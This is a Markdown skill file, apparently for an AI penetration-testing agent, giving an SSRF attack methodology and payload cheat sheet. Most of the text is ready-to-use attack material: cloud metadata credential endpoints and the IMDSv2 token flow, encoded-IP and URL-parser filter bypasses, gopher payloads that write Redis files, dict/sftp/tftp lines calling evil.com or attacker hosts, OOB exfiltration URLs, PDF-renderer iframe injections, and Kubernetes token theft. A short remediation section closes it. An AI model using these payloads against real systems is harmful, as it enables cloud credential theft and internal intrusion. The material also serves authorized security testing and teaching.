---
name: ssrf
description: Server-Side Request Forgery detection, filter-bypass, and exploitation — cloud metadata theft, internal network access, blind SSRF via OOB, and protocol abuse
---

# Server-Side Request Forgery (SSRF)

SSRF happens when an attacker manipulates a server into making HTTP (or other-protocol) requests
to an unintended location — because the server processes a user-supplied URL, IP, or hostname
without proper validation. Common exploitation paths: cloud metadata theft, internal file
disclosure, internal network discovery/port scanning, and sending crafted requests to internal-only
services (sometimes escalating to RCE on another internal host).

Example: `url = input("Enter URL:"); response = requests.get(url)` — an attacker supplies
`http://169.254.169.254/latest/meta-data/` and the server fetches AWS EC2 metadata on their behalf.

**Variants**: *basic* (the fetched content is reflected directly in the response), *blind* (no
content shown, but the request still happens — confirm via OOB), *semi-blind* (limited/indirect
signal — status codes, error text, or response length differ without full content leakage),
*time-based* (inferred purely from response timing deltas when there's no other signal),
*out-of-band* (a secondary channel — DNS/HTTP callback — used for confirmation or exfiltration).
Most real findings are a mix: start assuming blind, and upgrade your confidence as you find signal.

## Attack Surface

**Direct URL parameters** — the most obvious case. Any parameter (query string or body) that
accepts a URL or path:
- Common names: `?url=`, `?uri=`, `?link=`, `?src=`, `?destination=`, `?path=`, `?endpoint=`
- Real-world features: "translate this page," "check this link," "save an offline copy of a page"

**File import/upload features** — anything where the server fetches a file instead of you
uploading it directly:
- "Upload avatar from URL" — server downloads an image on your behalf
- Image/media processing services (resizing, filters, transcoding, format conversion)
- Document processors, and XML/JSON processors that support external entities
- XML/SVG processing — if the app accepts XML/SVG, XXE can be used to force an SSRF request

**Export & document generation** — one of the most productive places to find blind SSRF:
- HTML-to-PDF conversion ("export invoice," "download report"): the server renders HTML into a
  PDF, so injecting `<img src="http://your-server.com">` or `<link rel="stylesheet" href="...">`
  makes the renderer fetch attacker-controlled resources
- Any feature on the page that pulls in data from an external source

**Webhooks & integrations** — modern apps talk to other services constantly:
- Webhook/callback URL fields (e.g. "notify me at this URL when payment succeeds")
- Third-party integrations (Slack, GitHub, Trello, etc.), cloud storage integrations, monitoring
  systems, and API gateways/translation services that proxy a request on your behalf

**Hidden headers** — some backends (analytics/monitoring tools especially) read certain headers
and silently visit the URLs in them:
- `Referer` — server may visit the referring URL to see where traffic came from
- Proxy headers: `X-Forwarded-For`, `X-Forwarded-Host`, `Host`

**Internal API paths / reverse proxies** — in microservice architectures, a path segment is
sometimes used to route requests internally:
- Example: `/api/v1/proxy?path=/users` → try `/api/v1/proxy?path=http://localhost:80`

**API-specific surface** — when targeting an API for SSRF, look for requests that:
- Include full URLs or URL paths in the POST body or request parameters
- Include URLs in request headers (e.g. `Referer`)
- Accept user input that could lead to the server retrieving a resource on the user's behalf

**Blind-SSRF-prone features** (no response content shown back to you): avatar-from-URL import,
background report generation, webhook dispatch, video/media processing pipelines.

**Recon for hidden SSRF-prone paths via the Wayback Machine** — don't rely only on what's visible
on the site today:
1. Pull the domain's full historical URL list: `waybackurls`, `gau`, or directly:
   `https://web.archive.org/cdx/search/cdx?url=*.[target].com/*&output=text&fl=original&collapse=urlkey`
2. Grep the pulled URLs for SSRF-relevant parameter names: `url=`, `src=`, `link=`, `proxy=`,
   `fetch=`
3. Live-test old parameters against the current site with an OOB callback URL — a path removed
   from the UI may still be live in the backend

## Detection Techniques

**1. Baseline test.** Before anything else, submit a legitimate, allowed URL (e.g. an image URL
from the target's own domain, if the feature is an avatar upload). Confirm the feature works
normally and you know what a success response looks like (`200 OK`, image appears, etc.) — you
need this baseline to recognize a deviation later.

**2. Blacklist probing.** Submit a completely unrelated external URL (e.g. `http://example.com/test`
or a Burp Collaborator / Interactsh URL).
- **Request succeeds (server interacts with the external URL):** strong signal the protection is
  **blacklist-based** — it accepted your random URL, so your job now is just avoiding the specific
  banned words/patterns (`localhost`, `127.0.0.1`, `aws`, `internal`, etc.)
- **Request fails (error or rejection):** strong signal the server uses a **whitelist** or a strict
  IP filter, since it rejected a totally unrelated external URL

**3. Whitelist confirmation** (if the blacklist probe failed). Go back to the legitimate allowed
URL and make small modifications to see exactly where the filter reacts:
- Add a random path: `http://target.com/image.png/random`
- Add a query param: `http://target.com/image.png?test=1`
- Try a fake subdomain: `http://fake.target.com/image.png`

If the filter rejects even these small, domain-preserving tweaks, it's a **strict whitelist** —
pivot to hunting for an **Open Redirect** within the allowed domain, or a **URL parsing
inconsistency** between the filter and the actual fetcher.

**4. Protocol fuzzing.** Some filters only pattern-match strings and never check the scheme at
all. Instead of `http://`, try `file:///etc/passwd`, `gopher://127.0.0.1:80/`,
`dict://127.0.0.1:11211/`. If an alternate protocol succeeds, the filter is a weak blacklist that
never considered non-HTTP schemes.

**5. Error message analysis.** The rejection response often tells you the filter type:
- `400 Bad Request` / "Invalid Domain" / "Domain not allowed" → usually **whitelist**
- `403 Forbidden` / "Access to internal networks is blocked" → **blacklist** (it recognized an
  internal-network pattern specifically)
- `500 Internal Server Error` or severe slowness then timeout → the URL may have *passed* the
  filter but the server failed to fetch the resource, or the internal resource didn't respond —
  ambiguous on its own, don't treat it as confirmed bypass without corroborating evidence

**Quick mnemonic**: throw one random external URL → accepted ⇒ blacklist (bypass by wordplay);
rejected ⇒ whitelist (look for Open Redirect or parser inconsistencies).

**Blind SSRF confirmation via OOB.**
1. Generate a unique callback with Burp Collaborator or Interactsh (e.g. `http://unique-id.oast.me`)
2. Inject it into the target parameter (e.g. `{"url": "http://unique-id.oast.me"}`) and send
3. **Confirmation**: an inbound HTTP or DNS hit on your OOB server proves the backend actually
   visited the URL
4. **Escalation**: if the server evaluates/merges internal variables into the request, try blind
   exfiltration by appending them to the callback URL: `http://your-server.com/?data=[INTERNAL_DATA]`

## Exploitation & Validation

### Cloud metadata endpoints (once you have any SSRF primitive)

| Cloud | Endpoint | Required headers | Notes |
|---|---|---|---|
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | none | direct GET, easiest to exploit |
| AWS IMDSv2 | `http://169.254.169.254/latest/api/token` (PUT), then use the token | `X-aws-ec2-metadata-token: <token>` | blocks plain SSRF; also reduces the hop limit |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` | header is mandatory; `http://metadata` also works as a shorthand |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` | header mandatory, except `/metadata/v1/instanceinfo` which works without it |
| Azure WireServer | `http://168.63.129.16/machine/` | — | internal VM config endpoint |
| DigitalOcean | `http://169.254.169.254/metadata/v1/` | — | no header needed |
| Alibaba | `http://100.100.100.200/latest/meta-data/` | — | |
| AWS ECS | `http://169.254.170.2/v2/credentials/<GUID>` | — | needs the GUID from an env var |
| Oracle Cloud | `http://169.254.169.254/opc/v1/instance/` | — | |
| Equinix Metal | `http://169.254.169.254/metadata` | — | legacy `metadata.packet.net/userdata` now redirects here |
| DigitalOcean (alt) | `http://169.254.169.254/metadata/v1.json` | — | JSON form of the DigitalOcean endpoint above |
| OpenStack | `http://169.254.169.254/openstack/latest/meta_data.json` | — | |

Identify the hosting provider from response/recon data before picking which metadata endpoint to
try.

**AWS IMDSv2 token-flow bypass.** Many SSRF filters block the well-known IP `169.254.169.254` but
miss that IMDSv2 needs a two-step flow — PUT a token request, then GET with that token as a
header. If the vulnerable sink can be made to issue non-GET requests or set arbitrary headers,
this whole flow is exploitable through the SSRF, not just a plain GET:
```
# Step 1 — get a token (needs PUT + a custom header)
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600

# Step 2 — use it
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
X-aws-ec2-metadata-token: <TOKEN_FROM_STEP_1>
```
Realistic ways an app SSRF sink ends up supporting this: it accepts a `method` parameter alongside
`url` (`{"url": "...", "method": "PUT", "headers": {...}}`); it honors
`X-HTTP-Method-Override: PUT` on a proxying request; or it's a webhook/API-gateway feature that
was always meant to support arbitrary methods and headers. Check for all three before assuming
IMDSv2 protects the target.

### Blacklist bypass techniques

- **IP shorthand**: `127.1` instead of `127.0.0.1` (the OS zero-fills it)
- **Double URL encoding of a blocked path segment**: encode `a` twice → `%2561`, so `admin`
  becomes `/%2561dmin`
- **Combined**: `http://127.1/%2561dmin`
- **Zero IP**: `http://0/` or `http://0.0.0.0/` — Linux routes these to the local machine
- **Rare-but-valid address forms** (dropped zeros): `http://127.1`, `http://127.0.1`
- **127.0.0.0/8 CIDR**: the entire `/8` range is loopback — `http://127.127.127.127`,
  `http://127.0.1.3`, `http://127.0.0.0` all resolve locally
- **Encoded IP** — decimal: `http://2130706433/` = `127.0.0.1`, `http://3232235521/` =
  `192.168.0.1`, `http://2852039166/` = `169.254.169.254`; octal: `http://0177.0.0.1/`,
  `http://o177.0.0.1/`, `http://0o177.0.0.1/`, `http://q177.0.0.1/` (implementations differ on
  which octal prefix they accept); hex: `http://0x7f000001` = `127.0.0.1`,
  `http://0xa9fea9fe` = `169.254.169.254`
- **Domain-based localhost redirects**: `localtest.me` → `::1`, `localh.st` → `127.0.0.1`,
  `spoofed.[BURP_COLLABORATOR]`, `spoofed.redacted.oastify.com`; `nip.io` wildcard DNS maps
  `<anything>.<ip>.nip.io` to `<ip>` — e.g. `company.127.0.0.1.nip.io` → `127.0.0.1`
- **IPv6 forms**: unspecified `http://[::]:80/`; loopback `http://[0000::1]:80/`; IPv4-mapped
  `http://[0:0:0:0:0:ffff:127.0.0.1]`, `http://[::ffff:127.0.0.1]`; also try hostnames
  `ip6-localhost` / `ip6-loopback` (present in `/etc/hosts` on Linux, only works if the target
  server is listening on IPv6)
- **`.localhost` TLD**: any arbitrary subdomain of `.localhost` resolves to loopback, e.g.
  `PayloadsAllTheThings.localhost`
- **Case manipulation**: `http://LoCaLhOsT/` — some blacklists match case-sensitively
- **Schema/slash confusion**: `http:////localhost/` — extra slashes some parsers silently collapse
- **Percent-encoded octal/decimal octets**: `http://%32%31%36%2e%35%38%2e%32%31%34%2e%32%32%37`,
  `http://0330.072.0326.0343`, `http://033016553343`
- **Enclosed-alphanumeric Unicode homoglyphs**: circled/enclosed Unicode characters that render as
  normal letters but bypass literal-string blacklists, e.g. `http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ` = `example.com`;
  same idea with other Unicode lookalike scripts (e.g. `ⅰⅱⅲ.local`)
- **Malformed/NaN-like hostnames** (parser-bug curiosities, worth a quick try, inconsistent across
  stacks): `http://0xNaN.0xaN0NaN`, `http://NaN`, `http://0NaN.0NaN`

### Whitelist bypass via URL structure manipulation

- **Userinfo/credentials trick**: `http://localhost@target.com` — filter sees the allowed domain,
  fetcher connects to `localhost`
- **Fragment trick**: `http://localhost#@target.com` — some clients (e.g. curl) treat everything
  after `#` as a fragment and ignore it for the connection target
- **Double-encoded fragment**: if `#` itself is rejected, encode it twice as `%2523` —
  full example: `http://localhost%2523@target.com/admin`
- **Multiple `@`**: `http://foo@127.0.0.1:80@target.com/`
- **Unicode normalization**: full-width Japanese dot `。` instead of `.` (`http://127。0。0。1`)
  to dodge a naive dot-blocklist; full-width `ＮＮ` instead of `..` for path traversal
  (`http://target.com/sandbox/ＮＮ/passwd`) — common and effective against Node.js apps
- **Space injection**: `http://foo@127.0.0.1 @target.com/` — exploits parsing quirks in libraries
  like curl or Python's `urllib`
- **Extension bypass**: append a fake extension after `#` or `?` to satisfy a surface-level
  extension check: `file:///etc/passwd#.js`
- **Chaining with an Open Redirect** (strict whitelist that only allows same-domain URLs, but the
  same domain has its own redirect feature like `next=`, `path=`, `redirect=`):
  1. Prove the redirect works with an external URL: `/product/nextProduct?path=http://google.com`
  2. Chain it: point the redirect at your real internal target through the protected SSRF param,
     e.g. `stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin`
  3. URL-encode the chained `?`, `=`, `&` characters so the outer request doesn't misparse them
     (Burp Suite: `Ctrl+U`)
- **DNS spoofing an expired allowlisted domain**: if the whitelist trusts a specific domain and
  that domain's registration has lapsed (check expiry), register it yourself and point it at your
  own infrastructure — the SSRF filter's domain check passes legitimately
- **Subdomain takeover of an allowlisted domain**: if the whitelist trusts `*.target.com` and one
  of its subdomains has a dangling DNS record (points to a deprovisioned cloud resource — S3
  bucket, Heroku app, etc.), claim that resource and you control a fully allowlisted origin — this
  is the `subdomain_takeover` class in its own right, but it's also a direct SSRF-whitelist bypass
  when the takeover target is one of the allowed hosts
- **Host header / forwarding-header abuse**: against a permissive back-end proxy that trusts
  `Host`, `X-Forwarded-Host`, or similar routing headers, sending a manipulated header value can
  redirect where the backend actually connects even when the URL/path itself looks clean
- **DNS-over-HTTPS enumeration**: query a public DoH resolver directly
  (`https://dns.google/resolve?name=…`) from wherever you're testing to enumerate internal
  hostnames the target's infrastructure might resolve — useful recon input for whitelist-bypass
  domain guessing, independent of the target's own DNS

### URL parser inconsistency bypass

Different libraries parse ambiguous multi-`@`/backslash URLs differently — this is a rich bypass
surface (see Orange Tsai's "A New Era of SSRF" research):
```
http://127.1.1.1:80\@127.2.2.2:80/
http://127.1.1.1:80\@@127.2.2.2:80/
http://127.1.1.1:80:\@@127.2.2.2:80/
http://127.1.1.1:80#\@127.2.2.2:80/
http:127.0.0.1/            (missing "//" — some parsers normalize this to http://127.0.0.1/)
```
Example of divergence for `http://1.1.1.1 &@2.2.2.2# @3.3.3.3/`: Python `urllib2` treats `1.1.1.1`
as the destination; `requests` and browsers redirect to `2.2.2.2`; `urllib` resolves to `3.3.3.3`.
Test the same crafted URL through every layer involved (validator vs. actual fetcher) — the
mismatch is the vulnerability.

**PHP `filter_var()` bypass** (PHP ≤7.0.25-era `FILTER_VALIDATE_URL` quirks):
`http://test???test.com`, `0://evil.com:80;http://google.com:80/`.

### Redirect & DNS-rebinding bypasses

- **Redirect-based bypass**: host a redirect on a whitelisted domain that 30x's to the real
  internal target; use `307`/`308` to preserve HTTP method and body across the hop. To avoid
  standing up your own redirect infrastructure, a hosted redirector service can generate one-off
  redirect URLs for you (see References).
- **DNS rebinding**: use a domain that resolves to a different IP on alternating lookups (a
  rebinding utility service handles this — see References), verify the flip with `nslookup`
  before relying on it; useful against apps that validate the URL, then fetch it in a separate
  step (TOCTOU).

### Protocol/scheme exploitation (once you have any request primitive)

- **`file://`** — read local files: `file:///etc/passwd`, `file://\/\/etc/passwd`
- **`http://`** — arbitrary web fetch / internal port scanning:
  `ssrf.php?url=http://127.0.0.1:22`, `:80`, `:443`
- **`gopher://`** — craft raw TCP payloads to text-based protocols, e.g. SMTP:
  `gopher://localhost:25/_MAIL%20FROM:<attacker@example.com>%0D%0A` — very high-value against
  Redis/Memcache/FastCGI-style internal services. Concrete Redis example (writes a cron-style key
  via `CONFIG SET`/`SAVE` — the classic Redis-to-file-write primitive, full detail in
  `payloads/protocol_schemes.md`):
  `gopher://127.0.0.1:6379/_SET%20ssrfkey%20%22Hello%20SSRF%22%0D%0ACONFIG%20SET%20dir%20%2Ftmp%2F%0D%0ACONFIG%20SET%20dbfilename%20redis.dump%0D%0ASAVE%0D%0AQUIT`
- **`dict://`** — probe DICT-protocol services: `dict://<user>;<auth>@<host>:<port>/d:<word>:<database>:<n>`,
  e.g. `ssrf.php?url=dict://attacker:11111/`
- **`sftp://`** — `ssrf.php?url=sftp://evil.com:11111/`
- **`tftp://`** (UDP) — `ssrf.php?url=tftp://evil.com:12346/TESTUDPPACKET`
- **`ldap://`** — `ssrf.php?url=ldap://localhost:11211/%0astats%0aquit` (smuggling
  Memcache-style commands through an LDAP-labeled sink)
- **`netdoc://`** — Java wrapper useful when a payload needs literal `\n`/`\r` that other schemes
  choke on: `ssrf.php?url=netdoc:///etc/passwd`
- **`jar:scheme://domain/path!/`** — fully blind (no output), e.g. `jar:http://127.0.0.1!/`,
  `jar:https://127.0.0.1!/`, `jar:ftp://127.0.0.1!/`

### Inner-parser SSRF (when the direct path/URL param is well-protected)

If the endpoint blocks localhost/internal URLs directly, embed the malicious URL **inside the
content of an uploaded file** instead — e.g. `m3u8` playlist content saved with an `.mp3`
extension, or SVG markup inside a `.jpg` — to trick the library that actually parses the file
(FFmpeg, ImageMagick, etc.) into making the request on your behalf, bypassing the
path/extension-level filter entirely.

### SSRF via document/PDF renderers (often blind)

Any feature that outputs a PDF/report where you control some of the input text (name, template
title, address field, etc.):
1. Inject HTML/CSS into those fields:
   `<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>`,
   `<img src="http://127.0.0.1:8080/admin">`, or
   `<link rel="attachment" href="file:///etc/passwd">`
2. If the renderer strips raw `<iframe>`/`<img>` tags but still supports SVG, wrap the same idea
   in an SVG `foreignObject` (renderers that handle SVG-in-HTML for charts/graphics often still
   execute the embedded iframe):
   ```xml
   <svg xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1" width="800" height="500">
     <g>
       <foreignObject width="800" height="500">
         <body xmlns="http://www.w3.org/1999/xhtml">
           <iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="500"></iframe>
         </body>
       </foreignObject>
     </g>
   </svg>
   ```
3. Download and open the resulting PDF — if internal data (cloud secrets, localhost content)
   appears printed inside it, you've achieved SSRF through the renderer.

### SSRF redirect-status bypass

If the app blocks normal `301`/`302` redirects on a webhook/callback path, stand up your own
responder returning `303 See Other` or `307`/`308` instead — some implementations only special-case
the two most common redirect codes.

### Post-SSRF impact / escalation catalog

**Reachable via plain HTTP(s)** (often exploitable purely blind, chained via known gadget chains —
see References): Elasticsearch, WebLogic, Hashicorp Consul, Shellshock-vulnerable CGI, Apache
Druid, Apache Solr, PeopleSoft, Apache Struts, JBoss, Confluence, Jira, other Atlassian products,
OpenTSDB, Jenkins, Hystrix Dashboard, W3 Total Cache, Docker (daemon API), GitLab's Prometheus
Redis Exporter.

**Reachable via Gopher** (raw protocol crafting): Redis, Memcache, Apache Tomcat.

**SSRF → XSS upgrade**: when the SSRF has no direct high-value impact (segmented network, no file
read, response not reflected), try uploading/serving an SVG containing JavaScript through the
SSRF'd fetch path — some renderers execute it, turning a low-impact SSRF into stored/reflected XSS.

### Cloud-native / Kubernetes & container pivoting

When the SSRF vantage point is a container running in a cloud-native environment, the local
network has an entirely separate layer of high-value internal services beyond the generic ones
above. Full payload set in `payloads/kubernetes_container_pivot.md`; summary here:

- **Kubelet API** (often unauthenticated or weakly authenticated): `10250` (full API — list pods,
  execute commands in a container) and the legacy read-only `10255` (often still open)
- **Service account token theft**: `file:///var/run/secrets/kubernetes.io/serviceaccount/token`
  (via the SSRF's file-read path if it supports `file://`), then use that token as a Bearer
  credential against the Kubernetes API (`https://kubernetes.default.svc/api/v1/...`) to list
  pods/secrets in-cluster
- **Service mesh admin surfaces**: Istio/Envoy admin (`:15000`, `:15001` — config dump, certs,
  cluster/service topology), Pilot discovery (`:8080`), Linkerd proxy admin (`:4191`, `:4140`),
  Consul Connect agent (`:8500`) — these leak full mesh topology and sometimes certificates
- **Container runtime sockets**: Docker socket (`unix:///var/run/docker.sock`), containerd
  (`unix:///run/containerd/containerd.sock`), CRI-O (`unix:///var/run/crio/crio.sock`) — if the
  SSRF sink (or a chained gadget) can speak to a Unix socket, this is effectively host/node
  container control
- **Container-platform metadata services**: ECS Task Metadata v2/v3 (`169.254.170.2/v2/...`),
  GCP Cloud Run metadata, Azure Container Instances metadata — same shape as the cloud metadata
  table above but scoped to the container/task rather than the VM
- **Cluster-internal dashboards**: Kubernetes Dashboard, Prometheus, Grafana, ArgoCD, Rancher —
  typically reachable only via internal cluster DNS (`*.svc.cluster.local`), which an SSRF
  vantage point inside the cluster can resolve even though the outside world can't

### Framework-specific notes

- **Node.js**: `axios` URL-validation bypasses (including path-relative URL confusion,
  CVE-2024-39338 — fixed in ≥1.7.4, worth checking the target's pinned version); `http-proxy`
  misconfigurations; vulnerabilities in the (deprecated) `request` module
- **Python**: differences between `requests` and `urllib`/`urllib2` URL parsing (the same
  divergence noted above under parser-inconsistency bypasses); Flask/Django have their own SSRF
  prevention patterns worth checking if source is available
- **Java**: `URLConnection` handling quirks; Spring's built-in SSRF protections and where they
  fall short; Apache HttpClient behavior; Apache CXF Aegis databinding SSRF (CVE-2024-28752) —
  check dependency versions if source/SCA data is available

## False Positives

- A `500`/timeout after submitting a modified URL is **ambiguous on its own** — it can mean the
  URL passed the filter but the target host/port didn't respond, not necessarily a confirmed
  bypass. Corroborate with an OOB callback or a differential-timing baseline before calling it a
  finding.
- [Add your own — this section is otherwise still open for your notes.]

## Impact

- Cloud credential/metadata theft (AWS/GCP/Azure/DigitalOcean/Alibaba instance credentials)
- Local file disclosure via `file://`
- Internal network discovery and port scanning
- Sending crafted requests/packets to internal-only services — sometimes escalating to RCE on
  another internal host (via Gopher-smuggled protocols, exposed admin panels, known gadget chains)
- Blind data exfiltration via OOB callback parameters
- Escalation to stored/reflected XSS when direct SSRF impact is limited

**Real-world precedent** (useful for impact framing, not a substitute for demonstrating your own
target's actual impact): Capital One (2019) — cloud metadata service exploitation led to 100M+
customer records exposed; GitLab (2019) — improper URL validation in an import feature allowed
internal service access; Microsoft Purview (2025) — a misconfigured proxy endpoint allowed
metadata-service access, leading to cross-tenant data exposure.

## Reporting Notes

[Your own notes on scoring/write-up for SSRF findings go here.]

**Remediation guidance to include when source/config access allows a concrete recommendation**
(useful raw material for `reporter-agent`'s fix section — adapt to what's actually applicable):

- *Input validation*: strict URL validation with a trusted RFC-3986 parser; validate in stages —
  scheme first, then resolve and validate the IP/CIDR after DNS resolution (not before); use
  allowlists for domains and IP ranges rather than denylists; validate URL scheme explicitly
  (reject anything but the schemes actually needed)
- *Network controls*: segment internal networks from the fetching service; egress-filter at the
  network layer, not just in application code; disable unused URL schemes at the HTTP client
  level; block the IMDSv2 token-acquire path (`PUT /latest/api/token`) for workloads that don't
  need EC2 metadata; verify SNI matches the initial `Host` header on new TLS connections (mitigates
  HTTP/2 connection coalescing bypasses)
- *Application design*: prefer fetching by resource ID rather than an arbitrary attacker-supplied
  URL; where a URL genuinely must be accepted, terminate the fetch in a sandboxed egress proxy
  that re-validates the allowlist/IP-range *after* DNS resolution, not just on the raw string; for
  webhooks specifically, prefer signed callbacks (HMAC) and a queue-based fetcher over synchronous
  server-initiated requests; never follow redirects blindly — re-validate the target after every
  hop, and disallow redirects into private address space entirely

## References

- PortSwigger SSRF URL-validation bypass cheat sheet:
  `https://portswigger.net/web-security/ssrf/url-validation-bypass-cheat-sheet`
- PayloadsAllTheThings — Server Side Request Forgery:
  `swisskyrepo/PayloadsAllTheThings/Server Side Request Forgery/README.md`
- Orange Tsai — "A New Era of SSRF, Exploiting URL Parser in Trending Programming Languages"
  (referenced above for parser-inconsistency bypasses)
- assetnote/blind-ssrf-chains — gadget chains for blind SSRF post-exploitation
- `nip.io` — wildcard DNS-to-IP service, useful for localhost/internal-IP bypass domains
- DNS rebinding utilities: `1u.ms`, `rbndr.us` (format: `make-<ip1>-<ip2>-rbndr.us`), Singularity
  of Origin (GUI rebinding toolkit), `lockyfork/rebind` (self-hosted Docker rebinder),
  DNSRebindToolkit (Python, customizable)
- `r3dir.me` (Horlad) — hosted redirect service for redirect-based bypasses without your own
  redirect server
- Tooling: Burp Collaborator, Burp Param Miner, Burp Turbo Intruder, Interactsh, SSRFmap,
  Gopherus (gopher payload generator), SSRF Sheriff, FuzzDB (payload corpora)
- `references/raw_notes.txt` — your original raw notes this file was organized from
- `references/offensive-checklist-ssrf.md` — archived copy of
  `SnailSploit/offensive-checklist/ssrf.md`, the source for the Kubernetes/container-pivoting,
  IMDSv2-bypass, framework-specific, and remediation material added above

---

Supporting files for this vulnerability class live alongside this README:

- `wordlists/` — SSRF-prone parameter names for parameter mining
- `payloads/` — cloud metadata endpoints (incl. IMDSv2 bypass), localhost/IP bypass strings,
  URL-parser bypass strings, protocol-scheme payload examples, and Kubernetes/container pivot
  endpoints (see the files already seeded here, pulled from the sections above)
- `scripts/` — helper scripts (OOB spray tools, etc.) — empty for now, add your own

`ssrf-agent` reads this file first, then checks these three directories and uses whatever it
finds directly via `Bash`.
